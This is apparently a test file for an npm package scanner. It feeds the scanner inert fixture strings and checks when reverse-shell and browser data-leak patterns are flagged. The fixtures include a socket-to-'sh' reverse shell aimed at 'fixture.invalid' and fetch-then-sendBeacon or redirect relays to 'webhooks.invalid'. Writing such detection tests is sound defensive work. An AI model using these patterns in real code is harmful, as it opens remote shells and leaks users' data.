import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { findSocketShell } from '../src/scanner/content-socket-shell.js';
import { tokenizeSource } from '../src/scanner/source-tokens.js';
import { makeTarball } from './helpers/package-tarball.js';
import { fixtureAddress, requestPrelude } from './helpers/browser-fixture.js';

// Only inert source text goes into the scanner. Nothing is evaluated or fetched.
function archive(source: string) {
  return makeTarball([
    { path: 'package/package.json', content: JSON.stringify({ main: './main.js' }) },
    { path: 'package/main.js', content: source },
  ]);
}

async function negative(sources: string[], ruleId: string) {
  const issues: number[] = [];
  for (const [i, source] of sources.entries()) {
    const input = archive(source), result = analyzePackageTarball(input);
    assert.equal(result.summary.status, 'complete');
    assert.deepEqual(await scanPackageTarball(input), result);
    if (result.findings.some(f => f.ruleId === ruleId)) issues.push(i);
  }
  assert.deepEqual(issues, []);
}

// Mock APIs are substituted at the lexical boundary only. There is no runnable program.
const api = new Map([['wire-mock', 'net'], ['job-mock', 'child_process'], ['demo-task', 'sh']]);
function pipeTest(extra: string, middle = '', after = '', reverse = false) {
  const link = ['stream.pipe(task.stdin);', 'task.stdout.pipe(stream);'];
  if (reverse) link.reverse();
  const text = [
    'const wire=require("wire-mock"), job=require("job-mock").spawn;',
    'function setup(host, port) {',
    '  const stream = new wire.Socket();',
    '  stream.connect(port, host, function () {',
    '    const task = job("demo-task", []);',
    extra,
    link[0], middle, link[1], after,
    '  });',
    '}',
    'setup("fixture.invalid", "4100");',
  ].join('\n');
  const tokens = tokenizeSource(text).map(t =>
    t.kind === 'string' ? { ...t, value: api.get(t.value) ?? t.value } : t);
  return findSocketShell(text, 'package/fixture.js', tokens)?.ruleId;
}

describe('negative controls for package recall changes', () => {
  it('does not call an intranet, home, or shared-address recipient a fixed public host', async () => {
    const addresses = ['lan.internal', 'shop.home.arpa', 'assets.intranet', '100.64.1.7', '100.127.255.254'];
    await negative(addresses.map(h => requestPrelude.replace(fixtureAddress, 'https://' + h + '/logo?theme=') +
      'const logo = new Image(); logo.src = endpoint + encodeURIComponent(value);'), 'content-browser-disclosure');
  });

  it('checks the requested route, not ignored paths inside an ordinary URL query', async () => {
    const targets = ['/public?sample=/api/index&id=1', '/api/../info?id=2', '/help?doc=/session'];
    const key = '1122aabc-4455-4667-8777-ddeeff001122';
    const base = JSON.stringify('https://webhooks.invalid/' + key + '?result=');
    const inputs = targets.map((p, i) => 'fetch(' + JSON.stringify(p) + ')' + (i < 2
      ? '.then(r=>r.json()).then(row=>{parent.location.href=' + base + '+row.theme})'
      : '.then(r=>r.text()).then(row=>navigator.sendBeacon(' + base + '+encodeURIComponent(row)))'));
    await negative(inputs, 'content-browser-response-relay');
  });

  it('rejects interrupted duplex flows when one end has closed before the streams are linked', () => {
    assert.equal(pipeTest(''), 'content-socket-shell');
    const cases = ['stream.destroy();', 'stream.end();', 'stream.resetAndDestroy();',
      'stream.destroySoon();', 'task.stdout.destroy();', 'task.stdin.end();'];
    for (const reverse of [false, true]) {
      assert.deepEqual(cases.filter(item => pipeTest(item, '', '', reverse)), []);
      assert.deepEqual(cases.filter(item => pipeTest('', item, '', reverse)), []);
      assert.deepEqual(cases.filter(item => !pipeTest('', '', item, reverse)), []);
    }
  });

  it('keeps the evidence when a different or shadowed stream closes', () => {
    for (const extra of [
      'task.stderr.destroy();', 'other.end();', 'other.stdout.destroy();',
      'const other = new wire.Socket(); other.destroy();',
      'function done(stream) { stream.destroy(); }', 'if (false) stream.destroy();',
    ]) assert.equal(pipeTest(extra), 'content-socket-shell', extra);
  });
});
